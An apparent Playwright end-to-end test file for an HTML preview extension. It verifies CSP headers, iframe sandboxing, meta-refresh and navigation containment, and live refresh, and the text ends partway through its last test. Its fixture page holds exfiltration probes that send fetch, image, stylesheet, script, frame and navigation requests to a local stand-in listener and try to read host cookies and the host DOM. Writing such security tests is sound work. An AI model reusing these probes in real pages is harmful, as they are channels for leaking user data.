import { test, expect, type Page, type Frame } from '@playwright/test';
import { mkdirSync, writeFileSync, rmSync } from 'node:fs';
import { createServer, type Server as HttpServer, type IncomingMessage, type ServerResponse } from 'node:http';
import { join } from 'path';
import { apiGetConfig, createTaskViaApi, csrfFetch, deleteStored, ensureTaskStarted, getTaskData, navigateToTask, storageStatePath, signedInPage } from './helpers';

// HTML preview extension, end to end. The spec installs the local extension through install-local and then
// checks the Preview button (HTML family only), the code-view mirror contract (an unsaved edit and an
// external on-disk change both refresh the preview live), and the security model against a local egress
// listener:
//  - Scripts off (the default): the server serves script-src 'none', a sandbox attribute with no tokens and
//    no connect-src. The page renders like a browser with no JavaScript, nothing dynamic leaves, and the
//    document cannot navigate itself at all.
//  - Scripts on: a strict zero-egress CSP and opaque-origin isolation. The host's frame-src 'self' blocks an
//    external self-navigation before the request; a same-origin navigation out of the tree (including
//    <meta refresh>) the load-event watchdog contains: frame reset, token released, person warned.
//  - In-tree navigation: the document may navigate to any file in the project tree (links, JavaScript,
//    <meta refresh>). The watchdog asks the server's navigation record
//    (GET /api/preview-nav/{token}) and allows only a fresh in-tree serve; a navigated sibling document
//    carries the same doc CSP as the root document, and the live refresh is paused while the preview shows
//    another in-tree page.
// The fixtures live in a uniquely named directory under /tmp/kanban-test-repo, plus one root-level CSS file
// for the widened asset root; afterAll removes them.

const TEST_REPO = '/tmp/kanban-test-repo';
const TS = Date.now();
const FIXTURE_DIR = `${TEST_REPO}/html-preview-${TS}`;
const PAGE_FILE = 'index.html';
const PAGE2_FILE = 'page2.html';
const PAGE3_FILE = 'sub/page3.html';
const REFRESH_FILE = 'meta-refresh.html';
const REFRESH_IN_TREE_FILE = 'meta-refresh-2.html';
const ROOT_CSS_FILE = `preview-root-css-${TS}.css`;
const REL_CSS_FILE = 'rel.css';
const SVG_FILE = 'logo.svg';

// The egress listener records every request a previewed page sends outside the preview origin. Only the
// author-written static refs (STATIC_REFS) of a scripts-off preview may arrive; a scripts-on preview runs
// under a strict CSP and may send nothing, including the deliberate navigation attack. It serves valid
// content per path so a channel that is not blocked loads and is counted.
let egressServer: HttpServer;
let egressBase = '';
const egressRequests: string[] = [];
const STATIC_REFS = ['/style-static?ref=css', '/img-static?ref=img', '/frame-static?ref=frame'];

function handleEgress(req: IncomingMessage, res: ServerResponse) {
  egressRequests.push(`${req.method} ${req.url}`);
  const url = req.url || '';
  if (url.startsWith('/image') || url.startsWith('/img')) {
    // A 1x1 GIF, so an <img> the CSP does not block reaches its load handler.
    res.writeHead(200, { 'Content-Type': 'image/gif' });
    res.end(Buffer.from('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7', 'base64'));
    return;
  }
  if (url.startsWith('/style')) { res.writeHead(200, { 'Content-Type': 'text/css' }); res.end('/* egress */'); return; }
  if (url.startsWith('/script')) { res.writeHead(200, { 'Content-Type': 'text/javascript' }); res.end('/* egress */'); return; }
  res.writeHead(200, { 'Content-Type': 'text/html' });
  res.end('<html><body>egress</body></html>');
}

// The fixture page. The STATIC_REFS resources are author-written: a page with no scripts can only request
// what its author wrote. The <script> probes do nothing in scripts-off mode and run under the strict CSP in
// the scripts-on test, where every dynamic channel must be blocked. beforeAll builds it.
let HTML_FIXTURE = '';
function buildHtmlFixture(exfilBase: string): string {
  return `<!DOCTYPE html>
<html>
<head>
  <meta charset="utf-8">
  <link rel="stylesheet" href="/${ROOT_CSS_FILE}">
  <link rel="stylesheet" href="${REL_CSS_FILE}">
  <link rel="stylesheet" href="${exfilBase}/style-static?ref=css">
</head>
<body>
  <h1 id="title">HTML Preview Fixture</h1>
  <a id="to-page2" href="${PAGE2_FILE}">page 2</a>
  <p id="js-target">before</p>
  <div id="styled">styled box</div>
  <div id="rel-box">relative box</div>
  <img id="data-img" alt="dot" src="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='12' height='12'%3E%3Crect width='12' height='12' fill='limegreen'/%3E%3C/svg%3E">
  <img id="remote-img" alt="remote" width="1" height="1" src="${exfilBase}/img-static?ref=img">
  <iframe id="remote-frame" src="${exfilBase}/frame-static?ref=frame" style="width:0;height:0;border:0" title="remote"></iframe>
  <div id="probes"></div>
  <script>document.getElementById('js-target').textContent = 'JS-RAN-42';</script>
  <script>
    // Isolation + exfiltration probes (inert with scripts off); under
    // scripts-on + strict CSP, host access and every egress channel must be blocked.
    (function () {
      const EXFIL = '%%EXFIL_BASE%%';
      const r = {};
      const attempts = [];
      const track = (p) => attempts.push(Promise.resolve(p).catch(() => {}));
      try { void window.top.document.title; r.topDom = 'read'; }
      catch (e) { r.topDom = 'blocked'; }
      try { void window.localStorage; r.storage = 'available'; }
      catch (e) { r.storage = 'blocked'; }
      try { void document.cookie; r.cookie = 'readable'; }
      catch (e) { r.cookie = 'blocked'; }
      fetch('/api/projects').then(
        () => { r.api = 'readable'; },
        () => { r.api = 'rejected'; }
      );
      // fetch/XHR/WebSocket class -> connect-src 'none'
      track(fetch(EXFIL + '/fetch?leak=dynamic').then(
        () => { r.exfilFetch = 'sent'; },
        () => { r.exfilFetch = 'blocked'; }
      ));
      // Image beacon -> img-src 'self' data: blob:
      const img = new Image();
      track(new Promise((res) => {
        img.onload = () => { r.exfilImage = 'sent'; res(); };
        img.onerror = () => { r.exfilImage = 'blocked'; res(); };
        img.src = EXFIL + '/image?leak=dynamic';
      }));
      // Stylesheet/script load -> style-src / script-src (a wildcard there is a
      // live exfil channel — the load request itself carries the URL).
      const style = document.createElement('link');
      style.rel = 'stylesheet';
      style.href = EXFIL + '/style?leak=dynamic';
      document.head.appendChild(style);
      const script = document.createElement('script');
      script.src = EXFIL + '/script?leak=dynamic';
      document.head.appendChild(script);
      // External frame -> frame-src 'none'
      const frame = document.createElement('iframe');
      frame.src = EXFIL + '/frame?leak=dynamic';
      document.body.appendChild(frame);
      track(Promise.allSettled(attempts).then(() => {
        document.getElementById('probes').textContent = JSON.stringify(r);
      }));
    })();
  </script>
</body>
</html>`
    .replace(/%%EXFIL_BASE%%/g, () => exfilBase);
}

const CSS_FIXTURE = `#styled {
  color: rgb(255, 0, 85);
  background-color: rgb(10, 20, 30);
  padding: 4px;
}
`;

const REL_CSS_FIXTURE = `#rel-box {
  color: rgb(0, 170, 170);
}
`;

const SVG_FIXTURE = `<svg xmlns="http://www.w3.org/2000/svg" width="40" height="40"><rect width="40" height="40" fill="teal"/></svg>`;

// The meta-refresh fixture: <meta refresh> is the only self-navigation a page has without scripts. Its
// same-origin target (/api/health) is allowed by the host's frame-src 'self'. With scripts off the bare
// sandbox attribute refuses the redirect, because a redirect needs the allow-scripts keyword, and the
// preview stays. With scripts on the navigation happens and the watchdog contains it. The 2s delay lets the
// spec observe the static render first.
const REFRESH_FIXTURE = `<!DOCTYPE html>
<html>
<head>
  <meta charset="utf-8">
  <meta http-equiv="refresh" content="2;url=/api/health">
</head>
<body>
  <h1 id="title">META-REFRESH</h1>
</body>
</html>`;

// The in-tree <meta refresh> (scripts on): the refresh targets a sibling in the tree, which the watchdog
// must accept. The /api/health refresh above stays the out-of-tree containment case.
const REFRESH_IN_TREE_FIXTURE = `<!DOCTYPE html>
<html>
<head>
  <meta charset="utf-8">
  <meta http-equiv="refresh" content="2;url=${PAGE2_FILE}">
</head>
<body>
  <h1 id="title">META-REFRESH-INTREE</h1>
</body>
</html>`;

// The multi-page in-tree fixtures: index → page2 → sub/page3, and page2 links back to index.html — the
// document's self-reference, which serves the stored content rather than the file on disk.
const PAGE2_FIXTURE = `<!DOCTYPE html>
<html>
<head><meta charset="utf-8"></head>
<body>
  <h1 id="title">PAGE-2</h1>
  <a id="to-page3" href="${PAGE3_FILE}">page 3</a>
  <a id="to-index" href="${PAGE_FILE}">index</a>
</body>
</html>`;

const PAGE3_FIXTURE = `<!DOCTYPE html>
<html>
<head><meta charset="utf-8"></head>
<body>
  <h1 id="title">PAGE-3</h1>
</body>
</html>`;

// The task-view fixture, which lives in a task worktree: a minimal page with one title.
const TASK_FIXTURE = (tag: string) =>
    `<!DOCTYPE html><html><head><meta charset="utf-8"></head><body><h1 id="title">TASK-PREVIEW-${tag}</h1></body></html>`;

/** getWorktreeDir answers with a task's worktree host path, `<workspace_dir>/<projectId>/<taskId>`, read from the server config inside the page. */
async function getWorktreeDir(page: Page, projectId: string, taskId: string): Promise<string> {
    const config = await apiGetConfig(page);
    const workspaceDir = config?.workspace_dir || '';
    return join(workspaceDir, projectId, taskId);
}

/** previewTitle reads the previewed document's #title; the frame is replaced on every re-serve. */
async function previewTitle(page: Page): Promise<string | null> {
    const f = page.frames().find(fr => fr.url().includes('/api/preview/'));
    if (!f) return null;
    const el = f.locator('#title');
    return (await el.count()) > 0 ? el.textContent() : null;
}

/** beforeAll sets it: the two lanes are different servers, so the session file belongs to one lane. */
let storageState = '/tmp/kanban-test-storage-state.json';

async function installLocal(page: Page): Promise<void> {
  // The local author is the on-disk namespace directory, slugified; resolved the way the Settings UI resolves it.
  const res = await page.evaluate(async () => {
    const session = await (await fetch('/api/auth/session')).json();
    const csrf = session.csrf_token || '';
    const localRes = await fetch('/api/extensions/local');
    const local = await localRes.json();
    // A non-array here means the server could not scan its extensions directory at all
    // (500 "scan the extensions directory failed"); say so rather than fail inside .find().
    if (!Array.isArray(local)) throw new Error(`/api/extensions/local -> ${localRes.status}: ${JSON.stringify(local).slice(0, 300)}`);
    const entry = local.find((e: any) => e.name === 'html-preview');
    if (!entry) return { status: 404, text: 'html-preview not in local extensions list' };
    const r = await fetch('/api/extensions/install-local', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'X-CSRF-Token': csrf },
      credentials: 'include',
      body: JSON.stringify({ author: entry.author, name: entry.name }),
    });
    const text = await r.text(); // SSE stream; fetch resolves when install completes
    return { status: r.status, text };
  });
  // "already installed" means the extension is already there. Reading it as a failure would make this spec
  // depend on what an earlier run left behind.
  if (res.status === 409 && res.text.includes('already installed')) return;
  if (res.status !== 200 && res.status !== 201) {
    throw new Error(`install-local failed (${res.status}): ${res.text.slice(0, 300)}`);
  }
}

async function getHtmlPreviewExtId(page: Page): Promise<string> {
  return await page.evaluate(async () => {
    const res = await fetch('/api/extensions');
    const exts = await res.json();
    return exts.find((e: any) => e.name === 'html-preview')?.id || '';
  });
}

/**
 * testRepoProject finds the project global setup creates for TEST_REPO, looked up by path. The path is the
 * stable identity: the display name is the generic `test-project`, and other specs create same-named
 * siblings.
 */
async function testRepoProject(page: Page): Promise<{ id: string; name: string }> {
  return await page.evaluate(async (path) => {
    const res = await fetch('/api/projects');
    const projects = await res.json();
    if (!Array.isArray(projects)) throw new Error(`/api/projects -> ${res.status}: ${JSON.stringify(projects).slice(0, 200)}`);
    const mine = (projects as any[]).find((p) => p.path === path);
    return mine ? { id: mine.id, name: mine.name } : { id: '', name: '' };
  }, TEST_REPO);
}

/**
 * selectTestRepoProject opens TEST_REPO's project by deep link.
 *
 * A sidebar click is not enough: another worker's project may be selected first, and the explorer would list
 * that path instead — a path the server refuses (400 "path outside allowed project directory"), which leaves
 * the panel with no list at all. The deep link names the project.
 */
async function selectTestRepoProject(page: Page): Promise<void> {
  const { id, name } = await testRepoProject(page);
  expect(name, `a project exists for ${TEST_REPO}`).not.toBe('');
  // The row click is what mounts the project's explorer state; the deep link alone leaves the file explorer
  // unmounted.
  await page.locator(`a.project-item[href$="project=${id}"]`).click();
  await expect(page.locator('.top-bar')).toBeVisible({ timeout: 20000 });
}

/** Open the project explorer and open `file` (relative to repo root, with subfolders). */
async function openFile(page: Page, parts: string[]): Promise<void> {
  await page.goto('/'); // so the project lookup below has a document to fetch from
  await selectTestRepoProject(page);
  await page.waitForSelector('.top-bar', { timeout: 10000 });
  // The listing is a live `git status` of the repo: the slowest request on this machine during a full-suite
  // run. When it fails the explorer shows an error and does not retry, so reopen it the way a person would.
  // Keep the listing failures visible: an open-and-no-list run is otherwise indistinguishable from a slow run.
  const listingFailures: string[] = [];
  let lastPath = '(never read)';
  page.on('response', (res) => {
    const u = new URL(res.url());
    if (u.pathname !== '/api/fs') return;
    listingFailures.push(`${res.status()} ${u.searchParams.get('path')} ${res.status() >= 400 ? u.searchParams.get('project') : ''}`);
  });

  const row = (part: string) => page.locator('.file-browser-item', { hasText: part }).first();
  // A folder click fetches its children with the same unreliable listing, so every row is waited for
  // before it is clicked, and a wait that expires closes the explorer and re-walks from the root.
  // A blind click on an absent row burns the whole test timeout instead of failing one attempt.
  let lastError: Error | null = null;
  for (let attempt = 1; attempt <= 3; attempt++) {
    try {
      await page.locator('.explorer-btn').click();
      await expect(page.locator('.explorer-view')).toBeVisible({ timeout: 20000 });
      // The listing follows the folder the address bar names (docs/link-rows.md → The folder being
      // browsed), and an arriving explorer restores its saved tabs, so a reopened explorer can name
      // the last file's folder instead of the root. Committing the path field moves the listing the
      // way a person's own move does.
      const pathInput = page.locator('.file-browser-path-input');
      await pathInput.waitFor({ timeout: 10000 });
      await pathInput.fill(TEST_REPO);
      await pathInput.press('Enter');
      await expect(pathInput).toHaveValue(TEST_REPO, { timeout: 10000 });
      // The rows update after the address bar, so the listing may still hold the restored tab's
      // folder; wait for the row this walk starts from, then read the field again because the
      // restored tab can claim the address back while the rows update.
      await expect(row(parts[0])).toBeVisible({ timeout: 10000 });
      lastPath = await pathInput.inputValue();
      if (lastPath !== TEST_REPO) throw new Error(`path field held ${lastPath}, not the committed root`);
      for (let i = 0; i < parts.length; i++) {
        await expect(row(parts[i])).toBeVisible({ timeout: 10000 });
        if (i === parts.length - 1) {
          await row(parts[i]).click(); // the file itself; its editor is awaited below
          break;
        }
        // Only expand a folder whose child is not already listed, so a re-walk of a tree the last
        // attempt left expanded does not click its way back to collapsed.
        if (!(await row(parts[i + 1]).isVisible())) {
          await row(parts[i]).click();
          await expect(row(parts[i + 1])).toBeVisible({ timeout: 10000 });
        }
      }
      await expect(page.locator('.file-editor.active .cm-editor')).toBeVisible({ timeout: 10000 });
      return;
    } catch (err) {
      lastError = err instanceof Error ? err : new Error(String(err));
      await page.locator('.close-btn, [aria-label="Close explorer"]').first().click().catch(() => {});
      await page.waitForTimeout(500);
    }
  }
  throw new Error(
    `explorer never opened ${parts.join('/')}: ${lastError?.message ?? 'unknown'} ` +
    `(last path shown: ${lastPath}); /api/fs failures: ${listingFailures.join(' | ') || 'none reported'}`,
  );
}

function previewButton(page: Page) {
  return page.locator('.file-editor.active .ext-footer-btn', { hasText: 'Preview' });
}

/** previewFrameOf returns the nested preview frame, loaded from /api/preview/<token>/. */
async function previewFrameOf(page: Page): Promise<Frame> {
  for (let i = 0; i < 50; i++) {
    const f = page.frames().find(fr => fr.url().includes('/api/preview/'));
    if (f) return f;
    await page.waitForTimeout(200);
  }
  throw new Error('preview frame did not appear');
}

test.describe.serial('HTML Preview extension', () => {
  let extId = '';

  test.beforeAll(async ({ browser }, testInfo) => {
    storageState = storageStatePath(testInfo.project.name);
    // The egress listener comes first: the fixture's egress probes need its URL.
    egressServer = createServer(handleEgress);
    await new Promise<void>((resolve) => egressServer.listen(0, '127.0.0.1', resolve));
    egressBase = `http://127.0.0.1:${(egressServer.address() as { port: number }).port}`;
    HTML_FIXTURE = buildHtmlFixture(egressBase);

    mkdirSync(FIXTURE_DIR, { recursive: true });
    writeFileSync(join(FIXTURE_DIR, PAGE_FILE), HTML_FIXTURE);
    writeFileSync(join(FIXTURE_DIR, REFRESH_FILE), REFRESH_FIXTURE);
    // A root-relative /<ROOT_CSS_FILE> names the worktree root (the widened asset root), so this file lives
    // at the repo root with a unique name.
    writeFileSync(join(TEST_REPO, ROOT_CSS_FILE), CSS_FIXTURE);
    writeFileSync(join(FIXTURE_DIR, REL_CSS_FILE), REL_CSS_FIXTURE);
    writeFileSync(join(FIXTURE_DIR, SVG_FILE), SVG_FIXTURE);
    mkdirSync(join(FIXTURE_DIR, 'sub'), { recursive: true });
    writeFileSync(join(FIXTURE_DIR, PAGE2_FILE), PAGE2_FIXTURE);
    writeFileSync(join(FIXTURE_DIR, PAGE3_FILE), PAGE3_FIXTURE);
    writeFileSync(join(FIXTURE_DIR, REFRESH_IN_TREE_FILE), REFRESH_IN_TREE_FIXTURE);

    const { context, page } = await signedInPage(browser, { storageState });
    try {
      await installLocal(page);
      await expect.poll(() => getHtmlPreviewExtId(page), { timeout: 15000 }).not.toBe('');
      extId = await getHtmlPreviewExtId(page);
    } finally {
      await context.close();
    }
  });

  test.afterAll(async ({ browser }) => {
    // Final egress audit: only the author-written static refs of a scripts-off preview may have arrived.
    const unexpectedEgress = egressRequests.filter(
        r => !STATIC_REFS.some(ref => r.includes(ref)),
    );
    if (unexpectedEgress.length > 0) {
      throw new Error(`unexpected egress requests — exfiltration possible: ${unexpectedEgress.join(', ')}`);
    }
    if (egressServer) await new Promise<void>((resolve) => egressServer.close(() => resolve()));
    try {
      if (extId) {
        const { context, page } = await signedInPage(browser, { storageState });
        try {
          await page.evaluate(async (id) => {
            const session = await (await fetch('/api/auth/session')).json();
            await fetch(`/api/extensions/${id}`, {
              method: 'DELETE',
              headers: { 'X-CSRF-Token': session.csrf_token || '' },
              credentials: 'include',
            });
          }, extId);
        } finally {
          await context.close();
        }
      }
    } catch { /* best-effort cleanup */ }
    try { rmSync(FIXTURE_DIR, { recursive: true, force: true }); } catch { /* ignore */ }
    try { rmSync(join(TEST_REPO, ROOT_CSS_FILE), { force: true }); } catch { /* ignore */ }
  });

  test('Preview button appears for HTML/SVG files but not Markdown', async ({ page }) => {
    // Three openFile() calls are three app boots, three explorer listings and three CodeMirror mounts. The
    // default 45s expired under full-suite load while the product was fine, so this test gets a bigger budget
    // instead of fewer assertions.
    test.setTimeout(120000);
    await openFile(page, [`html-preview-${TS}`, PAGE_FILE]);
    await expect(previewButton(page)).toBeVisible({ timeout: 10000 });

    await openFile(page, ['README.md']);
    await expect(previewButton(page)).toHaveCount(0);

    await openFile(page, [`html-preview-${TS}`, SVG_FILE]);
    await expect(previewButton(page)).toBeVisible({ timeout: 10000 });
  });

  test('default preview: scripts off, static page renders, remote resources load, nothing dynamic leaves', async ({ page }) => {
    await openFile(page, [`html-preview-${TS}`, PAGE_FILE]);
    const btn = previewButton(page);
    await expect(btn).toBeVisible({ timeout: 10000 });

    // Capture the doc's server-set CSP header (inline meta tags can only tighten it).
    const docResponse = page.waitForResponse(
        (resp) => resp.url().includes('/api/preview/') && resp.request().resourceType() === 'document',
    );
    await btn.click();
    const csp = (await docResponse).headers()['content-security-policy'] || '';
    // Scripts off is the server's answer, not only the frame's attribute: the policy runs nothing and sends
    // nothing, while the page's own static refs still load (asserted below).
    expect(csp, 'scripts-off preview served with script-src none').toContain("script-src 'none'");
    expect(csp, 'scripts-off preview served with connect-src none').toContain("connect-src 'none'");
    expect(csp, 'scripts-off preview sandbox carries no tokens').toMatch(/(^|;\s*)sandbox\s*(;|$)/);

    await expect(page.locator('.file-editor.active .editor-wrapper')).toHaveCSS('display', 'none', { timeout: 10000 });
    await expect(btn).toHaveClass(/active/);

    // Bare sandbox attribute (no tokens → no scripts, inherited by embedded iframes).
    const extFrame = page.frames().find(fr => fr.url().includes('/extensions/') && fr.url().includes('html-preview'));
    expect(extFrame, 'extension frame present').toBeTruthy();
    const sandbox = await extFrame!.locator('#preview-frame').getAttribute('sandbox');
    expect(sandbox, 'nested frame sandbox attribute (scripts off)').toBe('');

    const frame = await previewFrameOf(page);

    await expect(frame.locator('#title')).toHaveText('HTML Preview Fixture', { timeout: 15000 });
    // A root-relative /<ROOT_CSS_FILE> is rewritten on the server side to the token's root, the worktree
    // root: the file lives at the repo root, one level above the document's directory (the widened asset
    // root).
    await expect(frame.locator('#styled')).toHaveCSS('color', 'rgb(255, 0, 85)', { timeout: 15000 });
    await expect(frame.locator('#styled')).toHaveCSS('background-color', 'rgb(10, 20, 30)');
    await expect(frame.locator('#rel-box')).toHaveCSS('color', 'rgb(0, 170, 170)');
    await expect(frame.locator('#data-img')).toBeVisible();

    // Scripts are off, so the fixture's inline script never ran.
    await expect(frame.locator('#js-target')).toHaveText('before');

    // The author-written static resources load: the page renders like one in a browser with no JavaScript.
    const baseline = 0; // first preview open of the run
    await expect.poll(
        () => egressRequests.filter(req => STATIC_REFS.some(ref => req.includes(ref))).length,
        { timeout: 15000 },
    ).toBe(baseline + STATIC_REFS.length);
    expect(egressRequests, 'no request may carry dynamic data').not.toContainEqual(expect.stringContaining('leak='));

    await btn.click();
    await expect(page.locator('.file-editor.active .editor-wrapper')).toBeVisible({ timeout: 10000 });
    await expect(btn).not.toHaveClass(/active/);
  });

  test('scripts-off with allow_network on: the served policy still refuses scripts', async ({ page }) => {
    // Scripts off with the network setting on: the served policy refuses scripts, and the frame no longer
    // asks for allow-scripts either, so the two locks say the same thing.
    await csrfFetch(page, `/api/extensions/${extId}`, { method: 'PUT', body: { config: { allow_scripts: false, allow_network: true } } });

    await openFile(page, [`html-preview-${TS}`, PAGE_FILE]);
    const btn = previewButton(page);
    await expect(btn).toBeVisible({ timeout: 10000 });

    const docResponse = page.waitForResponse(
        (resp) => resp.url().includes('/api/preview/') && resp.request().resourceType() === 'document',
    );
    await btn.click();
    const csp = (await docResponse).headers()['content-security-policy'] || '';
    expect(csp, 'scripts-off never selects a policy that permits scripts').toContain("script-src 'none'");
    expect(csp, 'scripts-off never opens an egress channel').toContain("connect-src 'none'");

    const extFrame = page.frames().find(fr => fr.url().includes('/extensions/') && fr.url().includes('html-preview'));
    expect(extFrame, 'extension frame present').toBeTruthy();
    expect(await extFrame!.locator('#preview-frame').getAttribute('sandbox'),
        'scripts off: the frame asks for nothing, and the served policy is what refuses them').toBe('');

    const frame = await previewFrameOf(page);
    await expect(frame.locator('#title')).toHaveText('HTML Preview Fixture', { timeout: 15000 });
    await expect(frame.locator('#js-target')).toHaveText('before', 'the page never ran');

    await btn.click();
    await expect(page.locator('.file-editor.active .editor-wrapper')).toBeVisible({ timeout: 10000 });
  });

  test('scripts-off meta-refresh: the bare sandbox refuses the redirect, preview stays', async ({ page }) => {
    // Both toggles are set explicitly off (the default), so the test does not depend on which test ran first.
    await csrfFetch(page, `/api/extensions/${extId}`, { method: 'PUT', body: { config: { allow_scripts: false, allow_network: false } } });

    await openFile(page, [`html-preview-${TS}`, REFRESH_FILE]);
    const btn = previewButton(page);
    await expect(btn).toBeVisible({ timeout: 10000 });

    const docResponse = page.waitForResponse(
        (resp) => resp.url().includes('/api/preview/') && resp.request().resourceType() === 'document',
    );
    await btn.click();
    const docUrl = (await docResponse).url();

    // The static page renders (the refresh happens after 2s).
    const frame = await previewFrameOf(page);
    await expect(frame.locator('#title')).toHaveText('META-REFRESH', { timeout: 10000 });

    // Well past the 2s refresh window: the bare sandbox refused the redirect, because it needs the
    // allow-scripts keyword. Nothing navigated, the token is still live, and no warning appeared. The
    // scripts-off guarantee is zero self-navigation, including <meta refresh>.
    await page.waitForTimeout(4000);
    await expect(frame.locator('#title')).toHaveText('META-REFRESH');
    await expect.poll(
        async () => (await page.request.get(docUrl)).status(),
        { timeout: 5000 },
    ).toBe(200);
    await expect(page.locator('[data-ext-modal]', { hasText: 'navigate away' })).toHaveCount(0);

    await btn.click();
    await expect(page.locator('.file-editor.active .editor-wrapper')).toBeVisible({ timeout: 10000 });
    await expect(btn).not.toHaveClass(/active/);
  });

  test('code-view edits (even unsaved) refresh the preview live', async ({ page }) => {
    await openFile(page, [`html-preview-${TS}`, PAGE_FILE]);
    const btn = previewButton(page);
    await expect(btn).toBeVisible({ timeout: 10000 });
    await btn.click();
    await expect(page.locator('.file-editor.active .editor-wrapper')).toHaveCSS('display', 'none', { timeout: 10000 });
    const frame = await previewFrameOf(page);
    await expect(frame.locator('#title')).toHaveText('HTML Preview Fixture', { timeout: 15000 });

    // Edit the code view only (the disk stays untouched): the preview must follow the unsaved buffer.
    const bufferOnly = `LIVE-BUFFER-${TS}`;
    const newContent = HTML_FIXTURE.replace('HTML Preview Fixture', bufferOnly);
    await page.evaluate((content) => {
      const cm = document.querySelector('.file-editor.active .cm-editor') as any;
      cm.__view.dispatch({
        changes: { from: 0, to: cm.__view.state.doc.length, insert: content },
      });
    }, newContent);

    // After the extension's 300ms debounce and a re-serve, the buffer content is live (no save, no disk write).
    await expect.poll(() => previewTitle(page), { timeout: 15000 }).toContain(bufferOnly);

    // Toggle off and drop the persisted editor draft so later tests open clean.
    await btn.click();
    await expect(page.locator('.file-editor.active .editor-wrapper')).toBeVisible({ timeout: 10000 });
    const filePath = join(FIXTURE_DIR, PAGE_FILE);
    await deleteStored(page, 'editor-drafts', filePath);
  });

  test('external on-disk changes refresh the code view and the preview live', async ({ page }) => {
    await openFile(page, [`html-preview-${TS}`, PAGE_FILE]);
    const btn = previewButton(page);
    await expect(btn).toBeVisible({ timeout: 10000 });
    await btn.click();
    await expect(page.locator('.file-editor.active .editor-wrapper')).toHaveCSS('display', 'none', { timeout: 10000 });
    const frame = await previewFrameOf(page);
    await expect(frame.locator('#title')).toHaveText('HTML Preview Fixture', { timeout: 15000 });

    // Change the file on disk (what a terminal or the agent does); the file-system watcher (500ms) reconciles
    // the code view, and the preview must mirror it.
    const updated = `LIVE-DISK-${TS}`;
    const newContent = HTML_FIXTURE.replace('HTML Preview Fixture', updated);
    const filePath = join(FIXTURE_DIR, PAGE_FILE);
    writeFileSync(filePath, newContent);
    try {
      // (a) The code view reconciles the on-disk content into the buffer.
      await expect.poll(() => page.evaluate(() => {
        const cm = document.querySelector('.file-editor.active .cm-editor') as any;
        return cm ? cm.__view.state.doc.toString() : '';
      }), { timeout: 20000 }).toContain(updated);
      // (b) The preview mirrors the code view.
      await expect.poll(() => previewTitle(page), { timeout: 20000 }).toContain(updated);
    } finally {
      // Restore the fixture for the tests after this one, then toggle off.
      writeFileSync(filePath, HTML_FIXTURE);
      await btn.click();
      await expect(page.locator('.file-editor.active .editor-wrapper')).toBeVisible({ timeout: 10000 });
    }
  });

  test('scripts-on preview: strict zero-egress CSP + navigation watchdog', async ({ page }) => {
    // Opt into scripts (an extension setting, read at extension init, so the file is reopened).
    await csrfFetch(page, `/api/extensions/${extId}`, { method: 'PUT', body: { config: { allow_scripts: true } } });

    await openFile(page, [`html-preview-${TS}`, PAGE_FILE]);
    const btn = previewButton(page);
    await expect(btn).toBeVisible({ timeout: 10000 });

    const docResponse = page.waitForResponse(
        (resp) => resp.url().includes('/api/preview/') && resp.request().resourceType() === 'document',
    );
    await btn.click();
    const docUrl = (await docResponse).url();
    const csp = (await docResponse).headers()['content-security-policy'] || '';

    // A strict policy: no '*' in any load-type directive, because a wildcard there is a live egress channel.
    expect(csp, 'strict CSP on the preview doc').toContain("connect-src 'none'");
    expect(csp, 'no wildcard in any load-type directive').not.toMatch(
        /(script|style|img|font|media|frame|worker|object)-src[^;]*\*/);

    // The allow-scripts token is set, and allow-same-origin still is not, which gives an opaque origin.
    const extFrame = page.frames().find(fr => fr.url().includes('/extensions/') && fr.url().includes('html-preview'));
    expect(extFrame, 'extension frame present').toBeTruthy();
    const sandbox = await extFrame!.locator('#preview-frame').getAttribute('sandbox');
    expect(sandbox, 'nested frame sandbox attribute (scripts on)').toBe('allow-scripts');

    const frame = await previewFrameOf(page);
    await expect(frame.locator('#probes')).not.toHaveText('', { timeout: 15000 });
    const probes = JSON.parse((await frame.locator('#probes').textContent())!);

    expect(probes.topDom, 'host DOM unreadable').toBe('blocked');
    expect(probes.storage, 'Web Storage unavailable').toBe('blocked');
    expect(probes.cookie, 'host cookies (session/CSRF) unreadable').toBe('blocked');
    expect(probes.api, 'host API responses unreadable (CORS)').toBe('rejected');
    // Every egress channel a script can drive is closed by the strict CSP.
    expect(probes.exfilFetch, 'fetch/XHR beacon blocked (connect-src none)').toBe('blocked');
    expect(probes.exfilImage, 'image beacon blocked (img-src restricted)').toBe('blocked');

    // With scripts on, even the static refs must be blocked: no new egress beyond the scripts-off ones from
    // the tests before this one.
    const expectedStaticCount = egressRequests.filter(req => STATIC_REFS.some(ref => req.includes(ref))).length;
    await expect.poll(
        () => egressRequests.filter(req => STATIC_REFS.some(ref => req.includes(ref))).length,
        { timeout: 10000 },
    ).toBe(expectedStaticCount);
    expect(egressRequests, 'no dynamic egress with scripts on').not.toContainEqual(expect.stringContaining('leak='));

    // A child frame's own navigation is governed by the frame-src of the document embedding it (the host CSP:
    // 'self'), so the attempt never reaches the listener. The error load of the blocked navigation starts the
    // watchdog: frame reset, token killed, person warned, editor restored.
    const egressBeforeNav = egressRequests.length;
    await frame.evaluate((nav) => { window.location = nav; }, `${egressBase}/nav?leak=nav-attack`);

    // The watchdog reset the frame: no /api/preview frame left.
    await expect.poll(
        () => page.frames().some(fr => fr.url().includes('/api/preview/')),
        { timeout: 10000 },
    ).toBe(false);
    // The navigation was blocked before the request: nothing reached the listener.
    expect(egressRequests, 'blocked navigation must not reach the egress listener').toHaveLength(egressBeforeNav);
    // The token of the served document is dead; releasing it is asynchronous (postMessage → DELETE).
    await expect.poll(
        async () => (await page.request.get(docUrl)).status(),
        { timeout: 10000 },
    ).toBe(404);
    // The person is told what happened, as an app-level modal.
    const modal = page.locator('[data-ext-modal]', { hasText: 'navigate away' });
    await expect(modal).toBeVisible({ timeout: 10000 });
    await modal.locator('[data-ext-modal-footer] button').click();
    await expect(modal).toHaveCount(0);
    await expect(page.locator('.file-editor.active .editor-wrapper')).toBeVisible({ timeout: 10000 });
  });

  test('scripts-on meta-refresh: same-origin navigation is allowed, the watchdog contains it', async ({ page }) => {
    // Scripts are on (the setting is read at extension init, so the file is reopened).
    await csrfFetch(page, `/api/extensions/${extId}`, { method: 'PUT', body: { config: { allow_scripts: true, allow_network: false } } });

    await openFile(page, [`html-preview-${TS}`, REFRESH_FILE]);
    const btn = previewButton(page);
    await expect(btn).toBeVisible({ timeout: 10000 });

